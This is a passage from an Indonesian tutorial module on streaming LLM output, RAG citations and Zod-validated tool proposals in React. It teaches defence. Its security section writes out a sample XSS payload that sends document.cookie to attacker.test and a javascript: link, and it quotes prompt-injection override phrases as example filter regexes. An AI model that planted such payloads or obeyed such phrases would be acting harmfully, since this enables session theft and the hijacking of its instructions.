# Modul 26 · Integrasi AI/LLM di Frontend (Streaming, RAG UI & MCP)

> **Track:** React (TypeScript 7 · Vite 8) · **Bagian VI:** Integrasi & topik khusus · **Level:** Lanjut · **Estimasi:** ±5 jam  
> **Prasyarat:** Menguasai `AbortController` (Modul 07), validasi Zod 4 (Modul 06), dan sanitasi XSS DOMPurify (Modul 14).

Modul ini membahas arsitektur frontend untuk mengonsumsi respons AI/LLM secara progresif melalui Web Streams, menampilkan sitasi dokumen RAG yang dapat diaudit, memvalidasi proposal tool call ala Model Context Protocol (MCP), serta menutup risiko XSS dan prompt injection berlapis di aplikasi React 19. Studi kasus utama mengikuti **AntreRapi Console**, yaitu konsol operasional dan penjadwalan SaaS booking multi-tenant untuk jadwal staf, slot layanan, check-in, dan antrean.

> [!NOTE]
> **Simulasi offline deterministik:** Proyek `kode/` modul ini adalah simulasi offline deterministik dan **tidak memasang SDK penyedia LLM eksternal** (seperti Vercel AI SDK, OpenAI, atau Anthropic SDK). Aliran NDJSON token, sitasi RAG, dan proposal tool call disimulasikan secara lokal melalui `ReadableStream` di dalam browser maupun Vitest agar seluruh pengujian berjalan cepat, berulang, dan deterministik tanpa API key ataupun ketergantungan jaringan eksternal.

## Tujuan pembelajaran

Setelah menyelesaikan modul ini, Anda mampu:

1. **Merancang** consumer streaming respons AI berbasis [ReadableStream](../../../05-lampiran/glosarium.md#readable-stream) NDJSON yang merakit potongan UTF-8 terbelah dengan `TextDecoder({ stream: true })`, menangani buffer baris, serta menghentikan pembacaan secara deterministik menggunakan [AbortController](../../../05-lampiran/glosarium.md#abort-controller).
2. **Membedakan** arsitektur request-response JSON blocking, Server-Sent Events ([SSE](../../../05-lampiran/glosarium.md#sse)), dan NDJSON di atas `fetch`, lengkap dengan trade-off latensi, dukungan header HTTP, pembatalan, dan [backpressure](../../../05-lampiran/glosarium.md#backpressure) pada React 19.
3. **Membuat** tampilan sitasi [RAG](../../../05-lampiran/glosarium.md#rag) terstruktur yang memisahkan fakta rujukan dokumen tenant dari teks generatif model agar staf operasional mudah memverifikasi rekomendasi jadwal.
4. **Mengonfigurasi** kontrak validasi proposal tool call (pola MCP / function calling) dengan [Zod](../../../05-lampiran/glosarium.md#zod) 4 berbasis [discriminated union](../../../05-lampiran/glosarium.md#discriminated-union) dan alur konfirmasi human-in-the-loop sebelum mutasi booking dijalankan.
5. **Menguji** sanitasi keluaran Markdown/HTML dari LLM dengan [DOMPurify](../../../05-lampiran/glosarium.md#dompurify) serta men-debug skenario pembatalan stream, [race condition](../../../05-lampiran/glosarium.md#race-condition), dan payload berbahaya pada suite Vitest 5.
6. **Menjelaskan** batas perlindungan heuristik prompt injection dan merancang lapisan keamanan deterministik di luar model sesuai prinsip pertahanan berlapis.

## Konsep

### Masalah yang diselesaikan

Pada aplikasi operasional seperti AntreRapi Console, staf resepsionis bekerja di bawah tekanan antrean tinggi. Ketika mereka bertanya kepada asisten AI — misalnya *"Cari slot kosong Poli Umum hari ini beserta aturan buffer check-in dan siapkan usulan booking"* — backend harus melakukan beberapa tahap: mengambil dokumen SOP tenant (retrieval), menyusun konteks, memanggil model bahasa, dan menghasilkan puluhan hingga ratusan token jawaban. Jika frontend hanya memakai pola `await fetch('/api/ai')` dan menunggu satu objek JSON utuh, seluruh layar akan membeku di balik loading spinner selama 8 hingga 20 detik. Dalam konteks UX operasional, jeda sepanjang itu menimbulkan dua masalah sekaligus: pengguna mengira aplikasi macet sehingga berulang kali menekan tombol kirim (memicu request ganda dan membebani kuota LLM), serta pengguna kehilangan kendali untuk menghentikan jawaban yang sudah terlihat melenceng di kalimat pertama.

Masalah kedua bukan soal latensi, melainkan **model kepercayaan**. Selama satu dekade terakhir, frontend terbiasa memperlakukan respons API internal sebagai data terstruktur yang relatif dapat diprediksi. Kehadiran LLM meruntuhkan asumsi tersebut. Keluaran model bersifat probabilistik, tidak deterministik, dan dapat dipengaruhi oleh teks tidak tepercaya yang masuk lewat prompt pengguna maupun dokumen eksternal yang diambil pada tahap RAG. Karena itu, teks Markdown dari AI berpotensi memuat payload [XSS](../../../05-lampiran/glosarium.md#xss), sementara objek JSON hasil function calling atau proposal tool dapat memuat nama aksi di luar daftar izin, parameter rusak, atau referensi `tenantSlug` yang salah.

Masalah ketiga adalah **akuntabilitas bisnis**. Dalam SaaS booking multi-tenant seperti `klinik-sehat.antrerapi.test` atau `bengkel-maju.antrerapi.test`, kesalahan satu klik dari asisten AI bisa menggeser jadwal pasien sungguhan, menghapus slot staf, atau memicu notifikasi salah alamat. Oleh karena itu, integrasi AI/LLM di frontend modern harus memecahkan tiga persoalan inti sekaligus: **umpan balik progresif yang dapat dibatalkan**, **grounding sumber data yang dapat diverifikasi**, dan **batas eksekusi aman sebelum mutasi menyentuh backend**.

### Arsitektur streaming `ReadableStream`, NDJSON, dan pembatalan `AbortController`

Mengapa Web Streams API dan format NDJSON (Newline-Delimited JSON) dipilih dalam modul ini? Mari kita bandingkan tiga strategi pengiriman respons AI dari BFF ke browser:

- **Blocking JSON (`application/json`):** Server menunggu model menyelesaikan seluruh jawaban baru mengirim respons. Implementasinya paling sederhana, namun Time to First Token (TTFT) buruk karena selalu sama dengan total waktu generasi. Strategi ini juga tidak memungkinkan pengguna membaca jawaban parsial atau menghemat biaya inferensi lewat pembatalan dini.
- **Server-Sent Events (`text/event-stream`):** Protokol standar satu arah di atas HTTP dengan fitur reconnect otomatis pada API `EventSource`. Kelemahannya, `EventSource` bawaan hanya mendukung metode `GET`, tidak fleksibel mengirim body JSON besar atau header kustom seperti `Authorization` dan `X-Tenant-Id`, serta perilaku reconnect otomatis justru bisa memicu pengiriman ulang prompt LLM berbayar bila tidak dimatikan. Meski SSE tetap dapat dibaca lewat `fetch` + `ReadableStream`, format event-nya (`data: ...\n\n`) membutuhkan parser framing tambahan.
- **NDJSON di atas `fetch` + `ReadableStream`:** Setiap baris diakhiri karakter newline (`\n`) dan merupakan satu objek JSON mandiri. Dengan `fetch`, aplikasi bebas memakai `POST`, mengirim payload riwayat percakapan beserta filter tenant, menyertakan cookie sesi `HttpOnly`, membaca setiap byte begitu tiba di jaringan via `response.body.getReader()`, dan membatalkan koneksi secara bersih lewat `AbortController`.

```mermaid
flowchart LR
    A["fetch() POST + AbortSignal"] --> B["ReadableStream<Uint8Array>"]
    B --> C["TextDecoder({ stream: true })"]
    C --> D["Line Buffer NDJSON"]
    D -->|"type: token"| E["escapeHtml + DOMPurify"]
    D -->|"type: citation"| F["Badge Sumber RAG"]
    D -->|"type: tool_proposal"| G["Zod 4 Validator"]
    E --> H["Output Jawaban Aman"]
    G --> I["Kartu Preview Konfirmasi"]
    I -->|"Setujui manual"| J["Server-side Auth + Mutasi"]
```

Ada dua jebakan teknis mendasar saat membaca aliran byte mentah di browser yang sering terlewat oleh engineer pemula:

1. **Fragmentasi karakter UTF-8 multibyte.** Satu chunk `Uint8Array` dari jaringan tidak pernah menjamin batas karakter maupun batas baris JSON. Karakter bahasa Indonesia mungkin sebagian besar satu byte ASCII, tetapi simbol seperti em-dash (`—`), tanda elipsis (`…`), emoji status, atau huruf non-Latin terdiri atas 2 hingga 4 byte UTF-8. Jika Anda memanggil `new TextDecoder().decode(value)` tanpa opsi `{ stream: true }`, byte yang terpotong di ujung chunk akan diubah menjadi karakter pengganti rusak (`U+FFFD` replacement character). Dengan `decoder.decode(value, { stream: true })`, decoder menahan byte sisa secara internal hingga chunk berikutnya tiba, dan pemanggilan terakhir `decoder.decode()` tanpa argumen setelah `done === true` memastikan tidak ada byte menggantung di buffer internal decoder.
2. **Fragmentasi baris JSON (framing).** Satu chunk dapat berisi separuh objek JSON, atau justru tiga baris JSON sekaligus yang menempel dalam satu paket TCP. Karena itu, Anda wajib memelihara variabel string `buffer`, menambahkan hasil decode ke `buffer`, memecahnya berdasarkan `\n`, lalu menyimpan elemen terakhir (`lines.pop() ?? ''`) kembali ke `buffer` karena elemen itu belum tentu selesai diakhiri newline. Hanya baris yang sudah lengkap diakhiri `\n` yang boleh di-parse dengan `JSON.parse`.

Siklus hidup pembatalan juga tidak kalah penting. Pada `ReadableStream`, sekadar memeriksa `if (signal.aborted)` di awal loop tidak cukup jika `await reader.read()` sedang menggantung menunggu chunk berikutnya dari jaringan lambat. Untuk benar-benar memutus pembacaan dan memberi tahu server agar menghentikan generasi token, Anda harus mendaftarkan listener `signal.addEventListener('abort', () => void reader.cancel(), { once: true })`. Setelah selesai — entah karena stream tamat, dibatalkan pengguna, atau melempar error parsing — blok `finally` wajib melepas listener dan memanggil `reader.releaseLock()`. Tanpa `releaseLock()`, stream tetap terkunci dan browser dapat menahan buffer memori lebih lama dari yang diperlukan.

```ts
// Contoh konseptual framing NDJSON dengan flush aman
const decoder = new TextDecoder();
let buffer = '';

while (true) {
  const { done, value } = await reader.read();
  if (done) break;
  buffer += decoder.decode(value, { stream: true });
  const lines = buffer.split('\n');
  buffer = lines.pop() ?? '';
  for (const line of lines) {
    if (line.trim()) dispatchEvent(JSON.parse(line));
  }
}
buffer += decoder.decode();
if (buffer.trim()) dispatchEvent(JSON.parse(buffer));
```

Dalam aplikasi nyata dengan kecepatan generasi tinggi (ratusan token per detik), memperbarui state React pada setiap chunk tunggal juga dapat memicu kerja render berlebihan pada pohon komponen besar. Pendekatan yang matang adalah memahami konsep [backpressure](../../../05-lampiran/glosarium.md#backpressure): untuk stream singkat seperti demo AntreRapi kita cukup memproses per event, sedangkan untuk konsol multi-panel berat Anda dapat mengelompokkan token ke buffer lokal lalu mem-flush state menggunakan `requestAnimationFrame` atau interval pendek (misalnya 30–50 ms) agar main thread tetap responsif terhadap klik tombol **Hentikan Stream** dan mempertahankan INP yang rendah.

### Anatomi antarmuka RAG (Retrieval-Augmented Generation) dan sitasi terstruktur

[RAG](../../../05-lampiran/glosarium.md#rag) bukanlah teknik "mengajarkan" model bahasa secara permanen, melainkan pola orkestrasi di sisi server yang menyisipkan potongan dokumen referensi paling relevan ke dalam konteks prompt sebelum model menyusun jawaban. Pada konsol AntreRapi, dokumen yang diindeks biasanya berupa SOP jam operasional poli, kebijakan keterlambatan check-in, aturan pembatalan slot, serta tarif layanan per tenant.

Dari sudut pandang frontend engineering, tantangan utama RAG UI adalah **kalibrasi kepercayaan pengguna**. Model bahasa sangat fasih menulis kalimat meyakinkan meskipun faktanya salah atau diambil dari dokumen SOP yang sudah kedaluwarsa. Karena itu, antarmuka RAG tidak boleh melebur nama dokumen ke dalam paragraf teks mentah buatan model saja. Sebaliknya, protokol streaming harus memisahkan jalur data:

- **Event `token`** hanya membawa fragmen bahasa alami yang di-render sebagai isi jawaban (setelah di-escape dan disanitasi).
- **Event `citation`** membawa metadata terstruktur dari layer retrieval di backend (`docId` dan `title`, serta di aplikasi production dapat diperluas dengan `version`, `updatedAtIso`, atau URL internal tenant).

Pemisahan ini punya dua keuntungan arsitektural. Pertama, UI dapat me-render badge sitasi yang konsisten, dapat diklik, dan terverifikasi terhadap daftar dokumen yang benar-benar dikembalikan retriever — bukan hasil karangan model. Kedua, bila pengguna berada di konteks tenant `klinik-sehat.antrerapi.test`, layer backend menjamin retriever memfilter dokumen berdasarkan `tenant_id` pengguna yang terautentikasi sehingga dokumen milik tenant lain (`salon-prima.antrerapi.test`) tidak pernah bocor ke UI.

Ketika teks asisten atau panel detail booking menampilkan angka biaya dan jadwal layanan, ikuti disiplin lokalisasi dan domain data yang konsisten: biaya selalu disimpan di data kontrak sebagai integer Rupiah lalu di-format saat tampil via `Intl.NumberFormat('id-ID', { style: 'currency', currency: 'IDR', maximumFractionDigits: 0 })`, sedangkan waktu booking selalu disimpan dalam UTC ISO-8601 (misalnya `2026-12-23T02:30:00Z`) lalu di-format ke zona waktu cabang tenant seperti `Asia/Jakarta` (WIB), `Asia/Makassar` (WITA), atau `Asia/Jayapura` (WIT). Anda tidak perlu membiarkan LLM menebak konversi zona waktu atau format harga dengan aritmetika teks bebas; kirim data terstruktur lalu format secara deterministik di UI.

### Model Context Protocol (MCP), proposal tool call, dan validasi Zod 4

Seiring berevolusinya asisten AI dari sekadar tanya-jawab menjadi asisten operasional, model perlu berinteraksi dengan sistem internal: mengecek ketersediaan slot, membaca antrean aktif, atau mengusulkan jadwal baru. **Model Context Protocol (MCP)** menstandarkan cara aplikasi host menghubungkan model bahasa ke sumber data (resources), templat (prompts), dan fungsi eksternal (tools) melalui kontrak skema yang eksplisit, bukan integrasi ad-hoc per penyedia LLM.

Kesalahan konseptual yang sering terjadi adalah mengira browser harus terhubung langsung ke server MCP dengan token akses penuh. Dalam arsitektur production, **BFF (Backend-for-Frontend) adalah MCP host/client yang memegang kredensial**, menegakkan RBAC/ABAC per tenant, dan membatasi daftar tool yang boleh diakses pengguna saat ini. Frontend hanya menerima **proposal tool call** hasil stream dari BFF — yakni niat terstruktur yang masih harus diperiksa ulang sebelum ditampilkan.

Di sisi frontend, mengapa kita masih perlu memvalidasi proposal dengan [Zod](../../../05-lampiran/glosarium.md#zod) 4 jika backend sudah memakai skema tool? Karena frontend menerapkan prinsip *defense-in-depth* dan *strict runtime boundary*:

- Payload stream dapat korup di tengah jaringan atau berubah akibat mismatch versi deployment antara BFF dan SPA.
- Jika backend pernah meneruskan objek JSON mentah dari LLM (terutama pada arsitektur legacy atau saat fase transisi), model bisa berhalusinasi menghasilkan tool tak dikenal seperti `drop_database` atau tanggal invalid seperti `2026-99-99`.
- Dengan `z.discriminatedUnion('tool', [...])`, TypeScript sekaligus mendapat narrowing tipe otomatis pada UI preview: saat `proposal.tool === 'propose_booking'`, properti `slotId` dan `serviceName` dijamin ada dan bertipe `string` tak kosong; saat `proposal.tool === 'check_slots'`, properti `dateIso` dijamin cocok dengan pola tanggal `YYYY-MM-DD`.

Perhatikan pula satu prinsip terpenting di UI tool call: **proposal bukan eksekusi**. Pada AntreRapi Console, event `tool_proposal` hanya boleh memunculkan kartu preview yang memuat ringkasan parameter (`tool`, `tenantSlug`, `slotId` atau `dateIso`) beserta tombol **Setujui Tool Call**. Pada aplikasi production, mengklik tombol tersebut mengirim request HTTP `POST` terautentikasi (lengkap dengan idempotency key dan token proposal bertanda tangan dari server) ke endpoint mutasi biasa di backend — tidak pernah langsung mengeksekusi perintah yang dikirim mentah dari teks model.

### Keamanan keluaran LLM: sanitasi XSS dan pertahanan prompt injection berlapis

Setiap kali Anda menaruh keluaran LLM di dalam DOM, anggaplah string tersebut setara dengan input pengguna anonim di internet. Risiko pertama adalah [XSS](../../../05-lampiran/glosarium.md#xss) langsung maupun tidak langsung (*indirect XSS* melalui dokumen RAG). Bayangkan seorang penyerang mendaftarkan catatan kunjungan berisi `<img src="x" onerror="fetch('https://attacker.test?c='+document.cookie)">` atau menyisipkan tautan `[Klik di sini](javascript:alert(1))` di halaman SOP wiki. Saat dokumen tersebut ditarik oleh pipeline RAG dan dikutip ulang oleh model, lalu frontend merendernya dengan `dangerouslySetInnerHTML`, skrip berbahaya akan berjalan dalam origin aplikasi AntreRapi dengan hak akses sesi staf klinik yang sedang login.

Oleh karena itu, pipeline rendering Markdown di modul ini memakai dua lapis keamanan sebelum menyentuh `dangerouslySetInnerHTML`:

1. **Escape HTML mentah terlebih dahulu.** Karakter `&`, `<`, dan `>` diubah menjadi entitas HTML (`&amp;`, `&lt;`, `&gt;`) sebelum sintaks Markdown terbatas (`**tebal**` dan `` `kode` ``) diubah menjadi tag HTML aman (`<strong>` dan `<code>`). Dengan cara ini, tag `<script>` atau `<img onerror=...>` di teks model tidak pernah diperlakukan sebagai elemen HTML sejak awal.
2. **Sanitasi allowlist dengan [DOMPurify](../../../05-lampiran/glosarium.md#dompurify).** Output HTML akhir tetap dilewatkan ke `DOMPurify.sanitize(html, { ALLOWED_TAGS: ['strong', 'code', 'br', 'p'], ALLOWED_ATTR: [] })`. Karena `ALLOWED_ATTR` kosong, seluruh atribut event handler (`onclick`, `onerror`, `onload`) maupun `href` berbahaya seperti `javascript:` otomatis dilucuti. Jika backend kelak mengirim fragmen HTML jadi, fungsi terpisah `sanitizeRawHtmlFragment` juga membatasi allowlist ke elemen tekstual murni tanpa atribut.

> [!NOTE]
> Perhatikan nuansa keamanan pada pipeline escape-lalu-sanitize: fungsi `escapeHtml` di proyek ini tidak meng-escape tanda kutip tunggal atau ganda karena `ALLOWED_ATTR` disetel kosong (`[]`) sehingga tidak ada nilai atribut HTML yang diinterpolasi. Jika suatu saat Anda memperluas renderer agar mendukung tag `<a>` dengan atribut `href`, Anda wajib menambahkan validasi protokol URL (`https:`/`http:` saja), memaksa `rel="noopener noreferrer"`, serta melakukan escape atribut secara ketat.

Risiko kedua yang lebih subtil adalah **prompt injection** (baik *direct* dari kotak input pengguna maupun *indirect* dari dokumen RAG, nama layanan, atau catatan pasien yang dibaca model). Anda mungkin tergoda memasang daftar regex penyaring kata kunci seperti `/ignore previous instructions/i` atau `/abaikan instruksi sebelumnya/i` untuk mendeteksi serangan ini. Penting untuk memahami batasnya secara jujur: **penyaringan teks atau pola prompt injection hanya bersifat heuristik lapisan tambahan (defense-in-depth), bukan proteksi mutlak.** Penyerang selalu dapat memparafrasekan instruksi, menyamarkan teks lewat encoding Base64, menyisipkan terjemahan lintas bahasa, memakai karakter Unicode serupa (*homoglyph*), atau memecah kalimat di beberapa kolom catatan berbeda.

Perlindungan nyata terhadap prompt injection wajib berada **di luar model** pada lapisan kode deterministik yang tidak dapat dinegosiasikan oleh prompt apa pun:

1. **Validasi skema Zod yang ketat** untuk setiap proposal tool call dan respons terstruktur, menolak aksi di luar allowlist dan tipe data yang melenceng.
2. **Otorisasi tool server-side dan isolasi multi-tenant**, memastikan server selalu memverifikasi sesi, peran pengguna, kepemilikan `tenantSlug`, serta batas rate-limit dari token autentikasi — bukan mempercayai nilai `tenantSlug` yang dikirim model.
3. **Konfirmasi human-in-the-loop** sebelum setiap mutasi yang berdampak pada jadwal, pembayaran, pembatalan, atau pengiriman pesan keluar.

Pendekatan arsitektural ini selaras dengan rekomendasi resmi pada [OWASP LLM Prompt Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html), yang menegaskan prinsip *least privilege*, pemisahan tegas antara data dan instruksi, validasi output terstruktur, serta persetujuan manusia untuk aksi sensitif. Di browser, Anda juga dapat memperkuat lapisan terakhir dengan header [CSP](../../../05-lampiran/glosarium.md#csp) ketat dan kebijakan [Trusted Types](../../../05-lampiran/glosarium.md#trusted-types) agar DOM sink seperti `innerHTML` tidak pernah menerima string tak tepercaya di luar policy `DOMPurify`.

### State machine streaming di React 19 dan efisiensi render

Salah satu sumber bug paling sulit dilacak pada UI chat AI adalah *impossible state* akibat boolean yang saling bertentangan — misalnya `isLoading: true` dan `hasError: true` sekaligus, atau tombol **Hentikan Stream** tetap aktif setelah stream lama dibatalkan oleh klik baru yang langsung dimulai pengguna. Saat merancang fitur ini untuk konsol yang lebih kompleks daripada demo `App`, memodelkan siklus streaming dengan [discriminated union](../../../05-lampiran/glosarium.md#discriminated-union) jauh lebih tahan banting:

```ts
type StreamUiState =
  | { readonly status: 'idle' }
  | { readonly status: 'streaming'; readonly requestId: string }
  | { readonly status: 'aborted'; readonly requestId: string }
  | { readonly status: 'completed'; readonly requestId: string }
  | { readonly status: 'error'; readonly requestId: string; readonly message: string };
```

Di samping state status tersebut, perhatikan cara menyimpan `AbortController`. Gunakan `useRef<AbortController | null>(null)` alih-alih `useState`, karena mengganti instance controller tidak perlu memicu re-render dan nilai ref selalu segar (bebas dari [stale closure](../../../05-lampiran/glosarium.md#stale-closure)) saat tombol **Hentikan Stream** atau permintaan baru memanggil `abortRef.current?.abort()`. Saat aplikasi berkembang ke banyak panel, pastikan pula Anda membersihkan controller pada cleanup `useEffect` saat komponen unmount agar pindah halaman tidak membiarkan stream latar belakang terus memanggil callback state.

Terkait efisiensi render di React 19, hindari kebiasaan legacy membungkus setiap fungsi kecil dan string hasil transformasi dengan `useMemo`/`useCallback` secara membabi buta. Untuk komponen ringkas seperti `App` di modul ini, menghitung `const safeHtml = renderSafeLlmMarkdown(outputText)` saat render sederhana dan jelas — dan bila kelak proyek mengaktifkan React Compiler (Modul 27), memoization halus akan ditangani otomatis tanpa noise manual. Optimasi manual yang benar-benar berdampak pada AI streaming justru terletak pada **membatasi frekuensi update state per detik** (throttling/batching token) dan memisahkan daftar pesan histori panjang ke komponen terisolasi agar token baru di pesan terakhir tidak me-render ulang seluruh percakapan lama.

### Legacy Bridge Note

Banyak aplikasi React generasi lama yang masih dibangun di atas CRA atau Webpack 4 belum memiliki infrastruktur streaming end-to-end maupun pola komponen modern. Gejala khasnya meliputi: pemanggilan `await fetch('/api/ai')` sekali jalan dengan spinner blocking 15 detik, manipulasi tanggal jadwal hasil AI memakai `moment.js` (menambah ukuran bundle dan rawan salah offset timezone), penggunaan UI kit monolitik kaku tanpa headless primitives untuk kartu preview konfirmasi/dialog aksesibel, serta penumpukan `useMemo`/`useCallback` manual di setiap komponen tanpa React Compiler. Pada halaman riwayat chat dengan ratusan pesan atau grafik metrik latensi token berbasis SVG/DOM berat tanpa virtualisasi, update per token dapat melumpuhkan interaksi tombol Stop.

Alih-alih menulis ulang frontend dan backend secara bersamaan dalam satu rilis berisiko (*big-bang rewrite*), terapkan pola jembatan bertahap seperti `streamWithLegacyFallback` (lihat Latihan 4). Adapter tersebut membungkus perbedaan sumber data di balik satu kontrak callback `onToken`: selama endpoint backend tertentu masih mengembalikan JSON penuh legacy, UI tetap berjalan mulus dengan memanggil `onToken(full)` sekali; begitu endpoint tersebut diaktifkan menjadi `ReadableStream` atau `AsyncIterable`, UI otomatis menampilkan token secara progresif tanpa mengubah komponen tampilan. Dalam migrasi bertahap yang sama, pindahkan konversi waktu ke `Intl.DateTimeFormat` bawaan browser, ganti komponen dialog konfirmasi monolitik dengan headless primitive yang aksesibel (fokus terkelola & Escape-to-close), dan alihkan build pipeline ke Vite 8 serta TypeScript 7.0 strict.

## Praktik

Seluruh berkas kode referensi berada di subfolder `kode/` dan terhubung langsung ke suite Vitest 5 serta skrip validasi `kode/uji.ps1`. Sebelum melangkah, pahami pemetaan berkasnya:

- `kode/src/ai/tool-call-schema.ts` — Skema Zod 4 `discriminatedUnion` untuk proposal tool call (`check_slots` dan `propose_booking`).
- `kode/src/ai/stream-client.ts` — Consumer `ReadableStream<Uint8Array>` NDJSON dengan `TextDecoder({ stream: true })`, dukungan `AbortSignal`, dan pemanggilan parser Zod untuk event `tool_proposal`.
- `kode/src/ai/safe-markdown.ts` — Escape HTML mentah diikuti sanitasi allowlist ketat `DOMPurify` untuk Markdown AI dan fragmen HTML.
- `kode/src/app.tsx` — Antarmuka asisten jadwal AntreRapi lengkap dengan tombol mulai/stop stream, area output tersanitasi, badge sitasi RAG, dan kartu konfirmasi human-in-the-loop.
- `kode/test/ai-streaming.test.tsx` — Pengujian unit dan integrasi UI memakai Vitest 5 dan Testing Library.

Catatan penting terkait struktur latihan: skema `kode/src/ai/tool-call-schema.ts` memodelkan `check_slots` dan `propose_booking` untuk aplikasi referensi AntreRapi, sedangkan pada `solusi/latihan-2/src/tool-preview.ts` Anda akan melatih variasi berbeda (`check_slots` dan `reschedule_booking` dengan `requiresUserConfirmation: z.literal(true)`).

### Langkah 1 · Menyiapkan skema kontrak tool call dengan Zod 4

Mulailah dari batas kontrak data sebelum menulis logika stream maupun UI. Berkas ini memastikan setiap proposal aksi yang datang dari stream AI divalidasi secara ketat pada runtime dan langsung menghasilkan tipe TypeScript yang sempit. Perhatikan bagaimana `z.discriminatedUnion('tool', ...)` mengunci nilai literal `tool` sehingga nama tool asing (seperti `drop_database`) atau format tanggal `dateIso` yang invalid langsung ditolak dan mengembalikan `null` lewat `safeParse`.

```ts
// File: src/ai/tool-call-schema.ts
import { z } from 'zod';

export const checkSlotsToolSchema = z.object({
  tool: z.literal('check_slots'),
  tenantSlug: z.string().min(1),
  dateIso: z.string().regex(/^\d{4}-\d{2}-\d{2}$/),
});

export const proposeBookingToolSchema = z.object({
  tool: z.literal('propose_booking'),
  tenantSlug: z.string().min(1),
  slotId: z.string().min(1),
  serviceName: z.string().min(1),
});

export const aiToolProposalSchema = z.discriminatedUnion('tool', [
  checkSlotsToolSchema,
  proposeBookingToolSchema,
]);

export type AiToolProposal = z.infer<typeof aiToolProposalSchema>;

export function parseAiToolProposal(raw: unknown): AiToolProposal | null {
  const parsed = aiToolProposalSchema.safeParse(raw);
  return parsed.success ? parsed.data : null;
}
```

### Langkah 2 · Membangun consumer `ReadableStream` NDJSON dan pembatalan `AbortController`

Langkah berikutnya adalah membangun modul pembaca stream yang terpisah dari React sehingga mudah diuji secara unit tanpa harus me-render komponen. Ada tiga hal penting di berkas berikut:

1. `params.signal?.addEventListener('abort', onAbort, { once: true })` langsung memanggil `reader.cancel()` ketika pengguna membatalkan stream.
2. `decoder.decode(value, { stream: true })` dipadukan dengan `buffer` baris agar potongan UTF-8 maupun JSON yang terpecah antar chunk tetap terurai utuh.
3. Blok `finally` menjamin listener `abort` dilepas dan `reader.releaseLock()` selalu dieksekusi dalam skenario normal, batal, maupun exception `JSON.parse`.

Satu detail implementasi yang layak Anda perhatikan pada baris flush akhir (sekitar baris 64–70): ketika stream selesai tanpa karakter newline terakhir di baris penutup, kode referensi ini saat ini hanya memproses ulang event bertipe `token`. Karena itu, produsen NDJSON di backend wajib mengakhiri setiap baris — khususnya `citation` dan `tool_proposal` — dengan `\n` (atau pada proyek production Anda dapat mengekstrak helper dispatch tunggal agar flush akhir memproses ketiga tipe event secara identik).

```ts
// File: src/ai/stream-client.ts
import { parseAiToolProposal, type AiToolProposal } from './tool-call-schema.ts';

export interface RagCitation {
  readonly docId: string;
  readonly title: string;
}

export type StreamChunkEvent =
  | { readonly type: 'token'; readonly text: string }
  | { readonly type: 'citation'; readonly citation: RagCitation }
  | { readonly type: 'tool_proposal'; readonly proposal: AiToolProposal };

export async function consumeNdjsonStream(params: {
  stream: ReadableStream<Uint8Array>;
  signal?: AbortSignal;
  onEvent: (event: StreamChunkEvent) => void;
}): Promise<{ aborted: boolean }> {
  const reader = params.stream.getReader();
  const decoder = new TextDecoder();
  let buffer = '';

  const onAbort = () => {
    void reader.cancel();
  };
  params.signal?.addEventListener('abort', onAbort, { once: true });

  try {
    while (true) {
      if (params.signal?.aborted) {
        return { aborted: true };
      }
      const { done, value } = await reader.read();
      if (done) break;

      buffer += decoder.decode(value, { stream: true });
      const lines = buffer.split('\n');
      buffer = lines.pop() ?? '';

      for (const line of lines) {
        const trimmed = line.trim();
        if (!trimmed) continue;
        const parsed = JSON.parse(trimmed) as Record<string, unknown>;
        if (parsed.type === 'token' && typeof parsed.text === 'string') {
          params.onEvent({ type: 'token', text: parsed.text });
        } else if (
          parsed.type === 'citation' &&
          typeof parsed.docId === 'string' &&
          typeof parsed.title === 'string'
        ) {
          params.onEvent({
            type: 'citation',
            citation: { docId: parsed.docId, title: parsed.title },
          });
        } else if (parsed.type === 'tool_proposal') {
          const proposal = parseAiToolProposal(parsed.payload);
          if (proposal) {
            params.onEvent({ type: 'tool_proposal', proposal });
          }
        }
      }
    }

    buffer += decoder.decode();
    if (buffer.trim()) {
      const parsed = JSON.parse(buffer.trim()) as Record<string, unknown>;
      if (parsed.type === 'token' && typeof parsed.text === 'string') {
        params.onEvent({ type: 'token', text: parsed.text });
      }
    }

    return { aborted: Boolean(params.signal?.aborted) };
  } finally {
    params.signal?.removeEventListener('abort', onAbort);
    reader.releaseLock();
  }
}
```

### Langkah 3 · Menyaring keluaran Markdown dan fragmen HTML dengan `DOMPurify`

Modul `safe-markdown.ts` menyediakan dua fungsi dengan peran yang berbeda: `renderSafeLlmMarkdown` untuk teks Markdown inline ringan (`**tebal**` dan `` `kode` ``) yang di-escape lebih dulu sebelum disaring `DOMPurify`, serta `sanitizeRawHtmlFragment` untuk fragmen HTML mentah yang langsung dibersihkan dengan allowlist sempit tanpa atribut. Dengan `ALLOWED_ATTR: []`, seluruh atribut event handler dan URL `javascript:` tidak mungkin lolos ke DOM.

```ts
// File: src/ai/safe-markdown.ts
import DOMPurify from 'dompurify';

function escapeHtml(text: string): string {
  return text
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

export function renderSafeLlmMarkdown(markdown: string): string {
  const withInline = markdown
    .split('\n')
    .map((line) => {
      const escaped = escapeHtml(line);
      return escaped
        .replace(/\*\*(.+?)\*\*/g, '<strong>$1</strong>')
        .replace(/`([^`]+)`/g, '<code>$1</code>');
    })
    .join('<br />');

  return DOMPurify.sanitize(withInline, {
    ALLOWED_TAGS: ['strong', 'code', 'br', 'p'],
    ALLOWED_ATTR: [],
  });
}

export function sanitizeRawHtmlFragment(rawHtml: string): string {
  return DOMPurify.sanitize(rawHtml, {
    ALLOWED_TAGS: ['p', 'strong', 'em', 'code', 'ul', 'li', 'br'],
    ALLOWED_ATTR: [],
  });
}
```

### Langkah 4 · Merangkai UI asisten AntreRapi di komponen React

Di `src/app.tsx`, perhatikan bagaimana komponen menerima prop opsional `streamFactory` dengan nilai default `createDemoStream`. Pola dependency injection sederhana melalui props ini memudahkan pengujian maupun integrasi future adapter tanpa mengotori komponen dengan mocking global. Perhatikan pula tiga aspek penting pada alur kerja komponen:

- Sebelum memulai stream baru, `abortRef.current?.abort()` selalu dipanggil untuk membatalkan request sebelumnya agar tidak terjadi tumpang tindih token.
- `outputText`, `citations`, dan `proposal` dipisahkan ke state sendiri-sendiri sehingga badge sitasi RAG (`[SOP-ANTRE-04] ...`) dan kartu preview tool call ter-render di luar blok `dangerouslySetInnerHTML`.
